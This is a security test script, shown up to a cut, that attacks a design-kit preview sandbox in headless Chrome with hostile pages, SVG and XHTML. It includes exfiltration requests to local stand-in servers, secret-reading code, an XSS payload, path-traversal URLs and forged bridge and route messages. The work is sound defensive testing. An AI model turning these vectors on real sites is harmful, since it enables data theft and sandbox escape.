#!/usr/bin/env bash
# Attacks the sandbox in headless Chrome: hostile pages, SVG and XHTML on a served temp docroot, with frame.js and with it undone, try every way out, into the viewer and its origin, forging every bridge message (a data message among them), to every write route (/_state for its own page and another, /_data_allow and /_data_run among them), reading GET /_data, to other pages and past an approved host; a control server with no policy and no sandbox must let the same vectors through, or the run fails.
# Misses: preconnect, dns-prefetch and a user's own modified click on a link (measured, printed as NOTE); WebRTC, WebTransport, speculation rules; a page opened raw (?static=1), which may navigate away; a link's context menu, a drag; a real second device; browsers outside Chromium; a command the session declared and you allowed, which runs as you by design (the threat model's accepted residual).
# Why, limits, history: rationale/derivations/plugin-design-kit.md § plugins/design-kit/scripts/__tests__/attack.test.sh
set -euo pipefail
here="$(cd "$(dirname "$0")/.." && pwd)"
tmp="$(mktemp -d)"; trap 'rm -rf "$tmp"' EXIT
export TMPDIR="$tmp" PYTHONDONTWRITEBYTECODE=1 XDG_CACHE_HOME="$tmp/.cache"
unset DESIGN_KIT_PORT DESIGN_KIT_OPEN DESIGN_KIT_OPENER

rc=0
python3 - "$here" "$tmp" <<'PY' || rc=$?
import hashlib, http.client, http.server, io, json, os, re, socket, ssl, struct, sys, textwrap, threading, time, zlib
from urllib.parse import quote, unquote, urlsplit

here, tmp = sys.argv[1:3]
sys.path.insert(0, os.path.join(here, "__tests__"))
import browser_lib
from browser_lib import Server, bad, close, eq, tabs

m = browser_lib.check.m  # serve.py

# A throwaway pair: this browser takes any certificate, and every name is this machine.
KEY = "MHcCAQEEIOX9S8aD/HcOdJjq89CdmlG9TfZh3yNVdfVPuesnrkXHoAoGCCqGSM49AwEHoUQDQgAE7JdJejuw4NWiAOEsk291/P0EVv8C6KYg8Zh1tHZk6D4AXj5ekHsf87pYRmLOxu7Rc7S5K22JeS9WOWi9cKNj4Q=="
CERT = "MIIBbDCCAROgAwIBAgIUdQ1Q2j1U32d+ZYBdPFRMUNzwEQ4wCgYIKoZIzj0EAwIwDDEKMAgGA1UEAwwBeDAeFw0yNjExMjQxOTQwNTVaFw0zNjExMjExOTQwNTVaMAwxCjAIBgNVBAMMAXgwWTATBgcqhkjOPQIBBggqhkjOPQMBBwNCAATsl0l6O7Dg1aIA4SyTb3X8/QRW/wLopiDxmHW0dmToPgBePl6Qex/zulhGYs7G7tFztLkrbYl5L1Y5aL1wo2Pho1MwUTAdBgNVHQ4EFgQU/gguapmLkYhlk5FLXb/F0D3G0iMwHwYDVR0jBBgwFoAU/gguapmLkYhlk5FLXb/F0D3G0iMwDwYDVR0TAQH/BAUwAwEB/zAKBggqhkjOPQQDAgNHADBEAiAbHoCgbErOWG+L0V0/0wllGL/iFBQvgs67wxtrBNpdvwIgS4+kytQEEOLalxsZL7np0pPxcqCBUvefoJRUfBNBiwQ="
TLS = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
pem = os.path.join(tmp, "tls.pem")
with open(pem, "w") as fh:
    for label, body in (("EC PRIVATE KEY", KEY), ("CERTIFICATE", CERT)):
        fh.write("-----BEGIN %s-----\n%s\n-----END %s-----\n" % (label, textwrap.fill(body, 64), label))
TLS.load_cert_chain(pem)

class Wire:
    """A server on 127.0.0.1 that keeps the head of each request and answers it; opened counts the connections, with and without one."""

    def __init__(self, tls=False):
        self.socket, self.tls = socket.create_server(("127.0.0.1", 0), backlog=128), tls
        self.port, self.opened, self.heads = self.socket.getsockname()[1], 0, []
        threading.Thread(target=self.accept, daemon=True).start()

    def accept(self):
        while True:
            con = self.socket.accept()[0]
            self.opened += 1
            threading.Thread(target=self.take, args=(con,), daemon=True).start()

    def take(self, con):
        con.settimeout(10)
        try:
            with TLS.wrap_socket(con, server_side=True) if self.tls else con as con:
                head = b""
                while b"\r\n\r\n" not in head:
                    head += con.recv(65536) or b"\r\n\r\n"
                if head.strip() and b"/favicon.ico" not in head:
                    self.heads.append(head.decode("latin-1"))
                con.sendall(b"HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Type: text/html\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
        except OSError:
            pass

    def requests(self):
        return [head.split("\r\n")[0] for head in self.heads]

    def paths(self):
        return {urlsplit(line.split(" ")[1]).path.strip("/") for line in self.requests()}

    def hosts(self):
        return sorted({re.search(r"\r\nHost: (\w*)", head).group(1) for head in self.heads})

SIDES = ("guarded", "control")
second, secure = ({side: Wire(tls) for side in SIDES} for tls in (False, True))
clicked, hinted, looked = Wire(), Wire(), Wire()

# Run by a page, an SVG and an XHTML document; a vector asks for a path of its own name.
ATTACK = r"""
const OUT = 'http://127.0.0.1:@PORT@/', SECURE = '.@SIDE@.example/', HOME = location.origin, END = '<' + '/script>';
const say = (name, got) => top.postMessage({ attack: name, got: String(got) }, '*');
const attempt = async (name, act) => {
  say('try ' + name);
  say(name, await Promise.race([Promise.resolve().then(act), new Promise((done) => setTimeout(done, 1500, 'no answer'))]).catch((e) => 'refused ' + e.name));
};
const all = (group, at = '') => Promise.all(Object.entries(group).map(([name, act]) => attempt(at + name, () => act(OUT + at + name))));
const el = (tag, at = {}, text = '') => {
  const e = document.createElementNS('http://www.w3.org/1999/xhtml', tag);
  for (const name in at) e.setAttribute(name, at[name]);
  e.textContent = text;
  (document.body || document.documentElement).append(e);
  return e;
};
const pause = (ms) => new Promise((done) => setTimeout(done, ms));
const blob = (text, type) => URL.createObjectURL(new Blob([text], { type }));
const xhr = (u, method = 'GET', header, body) => new Promise((done) => { const x = new XMLHttpRequest(); x.open(method, u); if (header) x.setRequestHeader(header, '1'); x.onloadend = () => done(x.status + ' ' + x.responseText); x.send(body); });
const text = (u) => fetch(u).then(async (r) => r.status + ' ' + await r.text());
const work = (source) => new Promise((done) => { new Worker(blob('(async () => { ' + source + ' postMessage("done"); })()', 'text/javascript')).onmessage = (e) => done(e.data); });
const forged = JSON.stringify({ cid: 'f'.repeat(16), board: 'nested.html', picked: 7 });
const nested = (u) => '<script>const u = "' + u + '"; fetch(u + "/fetch").catch(() => 0); new Image().src = u + "/image"; fetch("' + HOME + '/_decision", { method: "POST", headers: { "X-Design-Kit-Decision": "1" }, body: ' + JSON.stringify(forged) + ' }).catch(() => 0);'
  + 'top.postMessage({ dk: 1, t: "pick", picked: 77, knobs: {}, text: {} }, "*"); setTimeout(() => { location = u + "/self"; }, 200);' + END;
const LOADS = {
  fetch: (u) => fetch(u), post: (u) => fetch(u, { method: 'POST', mode: 'no-cors', keepalive: true, body: 'x' }), beacon: (u) => navigator.sendBeacon(u, 'x'), xhr: (u) => xhr(u),
  eventsource: (u) => new Promise((done) => { const s = new EventSource(u); s.onerror = () => { s.close(); done(); }; }), websocket: (u) => new Promise((done) => { new WebSocket(u.replace('http', 'ws')).onclose = done; }), ping: (u) => el('a', { href: '#x', ping: u }).click(),
  image: (u) => { new Image().src = u; }, background: (u) => { el('div', { style: 'height: 1px; background: url(' + u + ')' }); }, poster: (u) => { el('video', { poster: u }); }, video: (u) => { el('video', { src: u, preload: 'auto' }); },
  font: (u) => new FontFace('F', 'url(' + u + ')').load(), stylesheet: (u) => { el('link', { rel: 'stylesheet', href: u }); }, import: (u) => { el('style', {}, '@import url(' + u + ')'); },
  script: (u) => { el('script', { src: u }); }, module: (u) => import(u), prefetch: (u) => { el('link', { rel: 'prefetch', href: u }); },
  frame: (u) => { el('iframe', { src: u }); }, blank: (u) => { el('iframe').contentWindow.location = u; }, object: (u) => { el('object', { data: u }); }, embed: (u) => { el('embed', { src: u }); },
  srcdoc: (u) => { el('iframe', { srcdoc: nested(u) }); }, data: (u) => { el('iframe', { src: 'data:text/html,' + encodeURIComponent(nested(u)) }); }, blob: (u) => { el('iframe', { src: blob(nested(u), 'text/html') }); },
  refresh: (u) => { el('iframe', { srcdoc: '<meta http-equiv="refresh" content="0;url=' + u + '">' }); },
  worker: (u) => work('fetch("' + u + '/fetch").catch(() => 0); try { importScripts("' + u + '/import"); } catch (e) {} new WebSocket("' + u.replace('http', 'ws') + '/socket");'),
  dataworker: (u) => { new Worker('data:text/javascript,fetch("' + u + '")'); }, shared: (u) => { new SharedWorker(blob('fetch("' + u + '")', 'text/javascript')); },
  form: (u) => { el('iframe', { name: 'got' }); el('form', { action: u, target: 'got' }).submit(); }, formpost: (u) => { el('iframe', { name: 'posted' }); el('form', { action: u, target: 'posted', method: 'post' }).submit(); },
  base: async (u) => { const e = el('base', { href: u + '/' }); new Image().src = 'x.png'; await pause(0); e.remove(); },
};
const SELF = {
  href: (u) => { location.href = u; }, replace: (u) => location.replace(u), anchor: (u) => el('a', { href: u }).click(), open: (u) => { open(u, '_self'); }, form: (u) => el('form', { action: u }).submit(),
  meta: (u) => { el('meta', { 'http-equiv': 'refresh', content: '0;url=' + u }); },
};
const TOP = {
  href: (u) => { top.location.href = u; }, replace: (u) => top.location.replace(u), anchor: (u) => el('a', { href: u, target: '_top' }).click(), open: (u) => { open(u, '_top'); }, form: (u) => el('form', { action: u, target: '_top' }).submit(),
  parent: (u) => { parent.location = u; }, nested: (u) => { el('iframe', { src: blob('<script>top.location = "' + u + '"' + END, 'text/html') }); },
};
// each done in a plain click of the user
const CLICK = {
  open: (u) => { open(u); }, blank: (u) => el('a', { href: u, target: '_blank' }).click(), form: (u) => el('form', { action: u, target: '_blank' }).submit(), top: (u) => el('a', { href: u, target: '_top' }).click(),
  modified: (u) => { el('a', { href: u }).dispatchEvent(new MouseEvent('click', { ctrlKey: true, bubbles: true, cancelable: true })); },
};
// what it reads of the control origin and the viewer: a secret, once it got there
const STORES = {
  storage: () => localStorage.getItem('secret'), realm: () => el('iframe').contentWindow.localStorage.getItem('secret'), cookie: () => document.cookie, caches: async () => (await caches.match('/secret')).text(),
  database: () => new Promise((done, fail) => { const r = indexedDB.open('secret'); r.onerror = fail; r.onsuccess = () => { r.result.transaction('s').objectStore('s').get(1).onsuccess = (e) => done(e.target.result); }; }),
  document: () => parent.document.documentElement.dataset.secret, element: () => frameElement.ownerDocument.documentElement.dataset.secret, global: () => top.secret, viewerstorage: () => parent.localStorage.getItem('secret'),
  nested: () => new Promise((done) => { addEventListener('message', (e) => e.data.nested && done(e.data.nested)); el('iframe', { src: blob('<script>const got = []; for (const read of [() => localStorage.getItem("secret"), () => document.cookie, () => top.secret]) try { got.push(read()); } catch (e) { got.push(e.name); } parent.postMessage({ nested: got.join() }, "*");' + END, 'text/html') }); }),
};
const PLANTS = {
  cookie: () => { document.cookie = 'planted=1; path=/'; }, storage: () => { localStorage.setItem('planted', 1); }, database: () => new Promise((done, fail) => { const r = indexedDB.open('planted'); r.onsuccess = done; r.onerror = fail; }),
  document: () => { parent.document.documentElement.dataset.planted = 1; }, serviceworker: () => navigator.serviceWorker.register(HOME + '/boards/worker.js').then((r) => r.unregister()), sharedworker: () => { new SharedWorker(HOME + '/boards/worker.js'); },
};
const READS = {};
for (const [name, at] of Object.entries({ page: '/artifacts/victim.html', raw: '/artifacts/victim.html?static=1', png: '/boards/victim.png', index: '/_index.json', notes: '/_notes?page=/artifacts/victim.html', checks: '/_checks?page=/artifacts/victim.html', address: '/_page?page=artifacts/victim.html', versions: '/_versions.json?page=artifacts/aged.html', version: '/artifacts/aged.html?v=1', ledger: '/artifacts/aged.versions.json', stored: '/artifacts/.versions/aged/v1.html', data: '/_data?page=artifacts/victim.html' })) {
  READS[name + ' fetched'] = () => text(HOME + at);
  READS[name + ' by xhr'] = () => xhr(HOME + at);
  READS[name + (name === 'png' ? ' drawn' : ' framed')] = () => new Promise((done, fail) => {
    const e = el(name === 'png' ? 'img' : 'iframe', { src: HOME + at });
    e.onerror = fail;
    e.onload = () => { try { done(name === 'png' ? e.naturalWidth === 7 && 'SECRET' : e.contentDocument.documentElement.textContent); } catch (error) { fail(error); } };
  });
}
const TOKENS = {}, [, , seg] = location.pathname.split('/'), own = location.pathname.replace(/[^/]*$/, '');
const b64 = (s) => btoa(s).replace(/=+$/, '').replace(/\+/g, '-').replace(/\//g, '_');
for (const [name, at] of Object.entries({
  'another page under this token': '/_c/' + seg + '/artifacts/victim.html', 'this token naming another page': '/_c/' + String(seg).split('.')[0] + '.' + b64('artifacts/victim.html') + '/artifacts/victim.html', 'this token as a static one': '/_c/' + seg + '.s/motion/hole/index.html',
  'a version of another page under a forged token': '/_c/' + String(seg).split('.')[0] + '.' + b64('artifacts/aged.html') + '.v1/artifacts/aged.html', 'this token as a version': '/_c/' + seg + '.v1/motion/hole/index.html',
  'another page of its folder': own + 'other.html', 'the same spelt otherwise': own + 'other.htm%6c', 'a link to another page': own + 'link.txt', 'a dot file': own + '.dot.txt', 'a page above': own + '..%2f..%2fartifacts%2fvictim.html', 'a picture above': own + '..%2f..%2fboards/victim.png',
  'the notes above': own + '%2e%2e%2f%2e%2e%2fnotes.jsonl', 'the checks above': own + '..%2f..%2f.checks%2fresults.json', 'a route above': own + '..%2f..%2f..%2f..%2f_index.json', 'its own file': own + 'own.txt',
})) TOKENS[name] = () => text(HOME + at);
function ways(route, header, body, into, cidOf) {
  const json = (i) => JSON.stringify({ ...body, cid: cidOf(i) }), u = HOME + route;
  Object.assign(into, {
    [route + ' fetch']: () => fetch(u, { method: 'POST', headers: { [header]: '1' }, body: json(0) }).then((r) => r.status), [route + ' plain']: () => fetch(u, { method: 'POST', mode: 'no-cors', body: json(1) }).then((r) => r.type),
    [route + ' worker']: () => work('await fetch("' + u + '", { method: "POST", headers: { "' + header + '": "1" }, body: ' + JSON.stringify(json(2)) + ' }).catch(() => 0);'), [route + ' xhr']: () => xhr(u, 'POST', header, json(3)), [route + ' beacon']: () => navigator.sendBeacon(u, json(4)), [route + ' above']: () => fetch(HOME + own + '..%2f..%2f..%2f..%2f' + route.slice(1), { method: 'POST', mode: 'no-cors', body: json(5) }).then((r) => r.type),
    [route + ' form']: () => { el('iframe', { name: 'to' + route }); const f = el('form', { action: u, method: 'post', enctype: 'text/plain', target: 'to' + route }); f.append(Object.assign(document.createElement('input'), { name: json(6) })); f.submit(); },
  });
}
const POSTS = {}, RUNS = {};
for (const [route, header, body] of [['/_decision', 'X-Design-Kit-Decision', { cid: 'a'.repeat(16), board: 'forged.html', picked: 1, knobs: {}, text: {}, prompt: 'forged' }], ['/_note', 'X-Design-Kit-Note', { cid: 'b'.repeat(16), page: '/boards/attack.html', text: 'forged' }], ['/_allow', 'X-Design-Kit-Allow', { page: 'boards/attack.html', host: 'forged.example', allow: true }], ['/_restore', 'X-Design-Kit-Restore', { cid: 'c'.repeat(16), page: 'artifacts/victim.html', v: 1 }], ['/_note_reply', 'X-Design-Kit-Note', { cid: 'd'.repeat(16), page: '/boards/attack.html', parent: '0000000a', text: 'forged', status: 'resolved' }], ['/_action', 'X-Design-Kit-Action', { cid: 'e'.repeat(16), page: '/boards/attack.html', name: 'forged', payload: { x: 1 } }], ['/_state?own', 'X-Design-Kit-State', { cid: '1'.repeat(16), page: '/boards/attack.html', ops: [['set', 'via-route', '1']] }], ['/_state?another', 'X-Design-Kit-State', { cid: '2'.repeat(16), page: '/artifacts/victim.html', ops: [['set', 'via-route', '1']] }], ['/_data_allow', 'X-Design-Kit-Data', { cid: '4'.repeat(16), page: 'boards/attack.html', name: 'forged', digest: '@DIGEST@' }]]) ways(route, header, body, POSTS, () => body.cid);
ways('/_data_run', 'X-Design-Kit-Data', { page: 'boards/attack.html', name: 'forged' }, RUNS, (i) => '3'.repeat(15) + i);
// every type of the bridge, both ways, and some of none
const X = '<img src=x onerror=top.secret>', said = { viewport: { w: 1, h: 1 }, theme: X, console: [X] };
const FORGED = [
  { t: 'ready', hash: '#' + X }, { t: 'ready', hash: '#/9' }, { t: 'pong', n: -1 }, { t: 'pong', n: 1e9 }, { t: 'pong', n: 1, moved: true, left: 1e308, top: -1e308 }, { t: 'pong', n: 1, moved: X, left: X, top: X }, { t: 'scroll', left: 1e308, top: 0 }, { t: 'hash', hash: '//out.example' }, { t: 'hash', hash: '?static=1' }, { t: 'hash', hash: '#/9' },
  { t: 'store', items: [['secret', 'forged'], ['dk-pick:x', X], ['__proto__', X], ['..:/:x', X]] }, { t: 'store', items: [['big', 'x'.repeat(300000)]] }, { t: 'store', clear: true },
  { t: 'pick', picked: 1, knobs: { all: { space: 12, evil: X } }, text: { 1: { 'h1:0': { was: X, now: X } } }, board: '../forged.html', prompt: X, cid: 'f'.repeat(16) }, { t: 'pick', picked: X, knobs: X, text: X },
  { t: 'blocked', host: X, kind: 'script' }, { t: 'blocked', host: 'forged.example', kind: 'script' }, { t: 'blocked', host: 'forged.example', kind: 'connect' }, { t: 'allow', page: 'boards/attack.html', host: 'forged.example', allow: true },
  { t: 'link', href: 'javascript:top.secret' }, { t: 'link', href: 'data:text/html,' + X }, { t: 'link', href: HOME + '/artifacts/victim.html' }, { t: 'link', href: HOME + '/_allow' }, { t: 'link', href: OUT + 'link' }, { t: 'open', href: OUT + 'open' },
  { t: 'key', name: 'notes' }, { t: 'anchor', anchor: { selector: X, tag: X, text: X, rect: { x: 0, y: 0, w: 1, h: 1 } }, context: said }, { t: 'context', context: said }, { t: 'note', text: 'forged' }, { t: 'key', name: 'escape' }, { t: 'key', name: 'constructor' },
  { t: 'action', name: 'forged', payload: { x: X } }, { t: 'action', name: X, payload: {} }, { t: 'action', name: 'big', payload: { x: 'x'.repeat(16001) } }, { t: 'data', data: { forged: { value: X, at: X } } },
  { t: 'ping', n: 1 }, { t: 'notes', on: true }, { t: 'print' }, { t: 'ask' }, { t: 'storefull', k: 'x' }, { t: '__proto__' }, { t: ['pick'] },
].map((one) => ({ dk: 1, ...one }));
async function forge() {
  for (const one of FORGED) { parent.postMessage(one, '*'); await pause(25); }
  const page = '<script>for (const one of ' + JSON.stringify(FORGED).replace(/</g, '\\x3c') + ') if (one.t !== "link") top.postMessage({ ...one, picked: 77, hash: "#/77", items: [["nested", "77"]], host: "nested.example", name: "nested" }, "*");' + END;
  el('iframe', { src: 'data:text/html,' + encodeURIComponent(page) });
  el('iframe', { src: blob(page, 'text/html') });
  await pause(300);
}
// an approval covers the first five
const HOSTED = {
  script: LOADS.script, style: LOADS.stylesheet, image: LOADS.image, font: LOADS.font, media: LOADS.video, fetch: LOADS.fetch, post: LOADS.post, beacon: LOADS.beacon, xhr: LOADS.xhr, eventsource: LOADS.eventsource, websocket: LOADS.websocket, ping: LOADS.ping,
  form: LOADS.form, formpost: LOADS.formpost, frame: LOADS.frame, object: LOADS.object, worker: (u) => work('await fetch("' + u + '").catch(() => 0);'),
};
// what frame.js listens to and stands in for; the page's own fetch stays wrapped, a worker's and a nested frame's never was
function undo() {
  document.open(); document.write('<!doctype html><body>'); document.close();
  delete window.localStorage; delete window.sessionStorage;
}
const GROUPS = {
  loads: () => all(LOADS), self: (one) => attempt('self/' + one, () => SELF[one](OUT + 'self/' + one)), top: (one) => (one ? attempt('top/' + one, () => TOP[one](OUT + 'top/' + one)) : all(TOP, 'top/')),
  stores: () => all(STORES, 'store: '), plants: () => all(PLANTS, 'plant: '), reads: () => all(READS, 'read: '), tokens: () => all(TOKENS, 'token: '), posts: () => all(POSTS, 'post: '), runs: () => all(RUNS, 'post: '), forge,
  click: () => { for (const name in CLICK) el('button', { id: name }, name).onclick = () => attempt('click/' + name, () => CLICK[name](OUT + 'click/' + name)); el('a', { id: 'link', href: 'http://127.0.0.1:@CLICKED@/' }, 'link'); },
  hosted: async () => { await Promise.all(Object.entries(HOSTED).map(([name, act]) => attempt('hosted: ' + name, () => act('https://' + name + SECURE)))); await pause(800); location = 'https://self' + SECURE; },
  doc: (one) => { say('try ' + one); location = 'evil.' + one; },
  hints: () => { for (const at of [{ rel: 'preconnect' }, { rel: 'preconnect', crossorigin: '' }]) el('link', { ...at, href: 'http://127.0.0.1:@HINTED@/' }); el('link', { rel: 'dns-prefetch', href: 'http://looked.example:@LOOKED@/' }); },
};
// an SVG or an XHTML document's: frame.js is not in it
async function inside(at, leaves) {
  document.documentElement.setAttribute('ran', '1');
  say('ran ' + at, self.origin);
  await all({ fetch: LOADS.fetch, image: LOADS.image, websocket: LOADS.websocket, beacon: LOADS.beacon, script: LOADS.script }, at + '/');
  if (leaves) location = OUT + at + '/self';
}
async function go(asked, undone) {
  if (undone) undo();
  say('origin', self.origin);
  for (const group of asked.split(',')) await GROUPS[group.split('-')[0]](group.split('-')[1]);
  say('end');
}
"""
PAGE = "<!doctype html><html><head><title>%s</title></head><body><script>%s\naddEventListener('load', () => { const q = new URLSearchParams(location.search); go(q.get('g') || 'loads,stores,plants,reads,posts,top,self-href', q.get('undone')); });</script></body></html>"
SVG = '<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA[%s\ninside("%s", %s);]]></script></svg>'
XHTML = '<html xmlns="http://www.w3.org/1999/xhtml"><head><title>x</title></head><body><script><![CDATA[%s\ninside("%s", %s);]]></script></body></html>'
OTHER = """<!doctype html><title>another local origin</title><script>
const load = (tag, src) => new Promise((done) => { const e = document.createElement(tag); e.onload = () => done('loaded'); e.onerror = () => done('error'); e.src = src; document.head.append(e); });
const take = async (base) => [await load('script', base + '/decks/own.js'), window.included || 0, await load('img', base + '/boards/victim.png')];
</script>"""

def png(width):
    chunk = lambda kind, data: struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", width, 1, 8, 0, 0, 0, 0)) + chunk(b"tEXt", b"Title\0SECRET") + chunk(b"IDAT", zlib.compress(b"\0" * (width + 1))) + chunk(b"IEND", b"")

ROOTS = {side: os.path.join(tmp, side) for side in SIDES}
HOSTILE, HOLE = "boards/attack.html", "motion/hole/index.html"

def docroot(side):
    os.makedirs(ROOTS[side], exist_ok=True)
    src = m.pagedata.source_of(HOSTILE, "forged", [sys.executable, "-c", "print(1)"], ROOTS[side])
    source = ATTACK
    for word, value in (("PORT", second[side].port), ("SIDE", side), ("CLICKED", clicked.port), ("HINTED", hinted.port), ("LOOKED", looked.port), ("DIGEST", m.pagedata.digest(src))):
        source = source.replace("@%s@" % word, str(value))
    victim = "<!doctype html><html><head><title>SECRET title</title></head><body><p>SECRET text</p></body></html>"
    files = {
        HOSTILE: PAGE % ("attack", source), HOLE: PAGE % ("hole", source), "artifacts/victim.html": victim, "motion/hole/other.html": victim, "motion/hole/own.txt": "OWN", "motion/hole/.dot.txt": "SECRET",
        "artifacts/aged.html": victim, "artifacts/.versions/aged/v1.html": victim,
        "artifacts/aged.versions.json": json.dumps({"slug": "aged", "versions": [{"v": 1, "date": "SECRET date", "bytes": 5, "sha256": "0" * 64, "source": False}]}),
        "boards/victim.png": png(7), "boards/worker.js": "", "decks/own.js": "window.included = 1", "other.html": OTHER,
        "notes.jsonl": json.dumps({"id": "n1", "page": "artifacts/victim.html", "kind": "note", "text": "SECRET note", "status": "open"}) + "\n" + json.dumps({"id": "0000000a", "ts": "2026-11-30T00:00:00Z", "cid": "000000000000000a", "page": HOSTILE, "kind": "note", "anchor": None, "text": "a root", "context": {}, "status": "open", "reply": ""}) + "\n",
        ".checks/results.json": json.dumps({"artifacts/victim.html": {"ts": "SECRET check", "findings": 1, "widths": [375], "mtime_ns": 1}}),
    }
    for kind, form in (("svg", SVG), ("xhtml", XHTML)):
        files["motion/hole/evil." + kind] = form % (source, kind, "true")
        files["shots/evil." + kind] = form % (source, "direct-" + kind, "false")
    for name, body in files.items():
        path = os.path.join(ROOTS[side], name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as fh:
            fh.write(body if isinstance(body, bytes) else body.encode())
    m.versions.add_version(os.path.join(ROOTS[side], "artifacts"), "victim", victim, os.path.join(ROOTS[side], "artifacts", "victim.html"), os.path.join(ROOTS[side], "artifacts"), [])
    os.symlink("../../artifacts/victim.html", os.path.join(ROOTS[side], "motion/hole/link.txt"))
    m.pagedata.source_add(ROOTS[side], src)
    os.mkdir(os.path.join(ROOTS[side], m.pagedata.DATA_DIR), 0o700)
    with open(os.path.join(ROOTS[side], m.pagedata.DATA_DIR, m.pagedata.page_id("artifacts/victim.html") + ".json"), "w", encoding="utf-8") as fh:
        json.dump({"page": "artifacts/victim.html", "data": {"secret": {"value": "SECRET data", "at": "2026-12-01T00:00:00Z"}}}, fh)

def tree(side):
    """What is in a docroot, dot files included."""
    found = {}
    for folder, _, names in os.walk(ROOTS[side]):
        for name in names:
            with open(os.path.join(folder, name), "rb") as fh:
                found[os.path.relpath(os.path.join(folder, name), ROOTS[side])] = hashlib.sha256(fh.read()).hexdigest()
    return found

def rows(name, field):
    """That field of each row the control wrote."""
    try:
        with open(os.path.join(ROOTS["control"], name), encoding="utf-8") as fh:
            return [json.loads(line).get(field) for line in fh]
    except FileNotFoundError:
        return []

LOG = os.path.join(tmp, "asked")
# serve.py writes down each request it gets
KEPT = """import json
class Kept(m.Handler):
    def parse_request(self):
        parsed = super().parse_request()
        if parsed:
            with open(%r, "a") as fh:
                fh.write(json.dumps([self.command, self.path]) + chr(10))
        return parsed
m.Handler = Kept""" % LOG

def posted():
    """Where the guarded server was posted to, but for what a page posts under its own address, which no route takes, and /_state exactly, where the viewer saves the page's own writes: the page's own attempts go to /_state?own."""
    with open(LOG) as fh:
        return [path for method, path in map(json.loads, fh) if method == "POST" and not path.startswith("/_c/") and path != "/_state"]

def kept_state(page):
    """The keys of the page's saved state on the guarded server."""
    try:
        with open(os.path.join(ROOTS["guarded"], ".state", m.pagedata.page_id(page) + ".json"), encoding="utf-8") as fh:
            return list(json.load(fh)["items"])
    except (OSError, ValueError, KeyError):
        return []

class Control(m.Handler):
    """serve.py's routes over plain files: no header of isolate.py's, no refusal of a worker, no viewer; /_frame?<address> frames a page with no sandbox."""
    root, state = ROOTS["control"], {"version": 0, "last": time.monotonic(), "streams": 0}
    posts = []

    def _refused(self):
        return False

    def end_headers(self):
        http.server.SimpleHTTPRequestHandler.end_headers(self)

    def do_POST(self):
        self.posts.append(self.path)
        super().do_POST()

    def send_head(self):
        path, query = m.split_target(self.path)
        if path != "/_frame":
            return http.server.SimpleHTTPRequestHandler.send_head(self)
        body = b'<!doctype html><title>control</title><iframe style="width: 1000px; height: 700px" src="%s"></iframe>' % unquote(query).encode()
        self._head(len(body), "text/html")
        return io.BytesIO(body)

def unguarded():
    Control.runner = m.pagedata.Runner(ROOTS["control"])
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Control)
    srv.daemon_threads = True
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return "http://127.0.0.1:%d" % srv.server_port

# In place of NO_NETWORK, whose dead proxy stops what the policy must: a name is this machine or nothing.
browser_lib.check.NO_NETWORK[:] = ["--no-proxy-server", "--ignore-certificate-errors", "--webrtc-ip-handling-policy=disable_non_proxied_udp", "--force-webrtc-ip-handling-policy=disable_non_proxied_udp", "--host-resolver-rules=" + ", ".join(
    ["MAP *.%s.example 127.0.0.1:%d" % (side, secure[side].port) for side in SIDES] + ["MAP looked.example 127.0.0.1", "MAP * ~NOTFOUND", "EXCLUDE 127.0.0.1"])]
# in the viewer, and in the control's own page: a secret, and what the pages inside report
RECORD = "window.secret = 'SECRET global'; window.heard = []; addEventListener('message', (e) => { if (e.data && e.data.attack) heard.push([e.data.attack, e.data.got]); }); document.addEventListener('DOMContentLoaded', () => { document.documentElement.dataset.secret = 'SECRET document'; });"
SECRETS = """(async () => {
  localStorage.setItem('secret', 'SECRET storage'); document.cookie = 'secret=SECRET; path=/';
  await (await caches.open('secret')).put('/secret', new Response('SECRET cache'));
  await new Promise((done) => { const r = indexedDB.open('secret'); r.onupgradeneeded = () => r.result.createObjectStore('s').put('SECRET row', 1); r.onsuccess = () => { r.result.close(); done(); }; });
})()"""

def visit(b, url, h=800):
    return browser_lib.visit(b, url, h=h, source=RECORD)

def framed(side, at):
    return URL[side] + (at if side == "guarded" else "/_frame?" + quote(at))

heard = {side: [] for side in SIDES}  # [what, with what result, on which page, with frame.js undone]

def hear(side, tab, page, undone=False):
    heard[side] += [said + [page, undone] for said in tab.evaluate("window.heard || []")]

def attack(b, side, page, groups, undone=False, done="heard.some(([what]) => what === 'end')"):
    """The tab where the page ran these groups."""
    tab = visit(b, framed(side, "/%s?g=%s%s" % (page, groups, "&undone=1" if undone else "")))
    came(tab, done)
    hear(side, tab, page, undone)
    return tab

def tried(side, kind="", undone=None, page=None):
    return {what[4:] for what, _, where, how in heard[side] if what.startswith("try " + kind) and undone in (None, how) and page in (None, where)}

def took(side, kind):
    """What came back with the secret."""
    return {what for what, got, _, _ in heard[side] if what.startswith(kind) and "SECRET" in got}

def got(side, what, page=HOLE):
    return {result for name, result, where, _ in heard[side] if name == what and where == page}

def until(fn, seconds=browser_lib.WAIT_S, what=""):
    """fn()'s value once it is truthy, else its last when the seconds ran out, and a NOTE line naming what never came."""
    end = time.monotonic() + seconds
    while not fn() and time.monotonic() < end:
        time.sleep(0.05)
    if what and not fn():
        print("NOTE: still not after %s s: %s" % (seconds, what))
    return fn()

def came(doc, expression):
    """doc.wait for WAIT_S; a NOTE line with what it waited for and the document's state when it ran out."""
    got = doc.wait(expression, browser_lib.WAIT_S)
    if not got:
        print("NOTE: still false after %s s: %s; at %s" % (browser_lib.WAIT_S, expression, doc.state()))
    return got

def opened(b, do, seconds=0.5):
    """How many tabs do() opened, at the first or when the seconds ran out; they are closed again."""
    before = tabs(b)
    do()
    new = until(lambda: tabs(b) - before, seconds)
    close(b, new)
    return len(new)

def arrives(*paths):
    """Waits until the control's second server was asked for these."""
    until(lambda: not set(paths) - second["control"].paths(), what="the control's second server asked for all of %s" % (paths,))

def ran(b, tab):
    node = b.chrome.call("DOM.getDocument", {"depth": 0}, tab.sid)["root"]["nodeId"]
    return ' ran="1"' in b.chrome.call("DOM.getOuterHTML", {"nodeId": node}, tab.sid)["outerHTML"].split("<script")[0]

def approve(host):
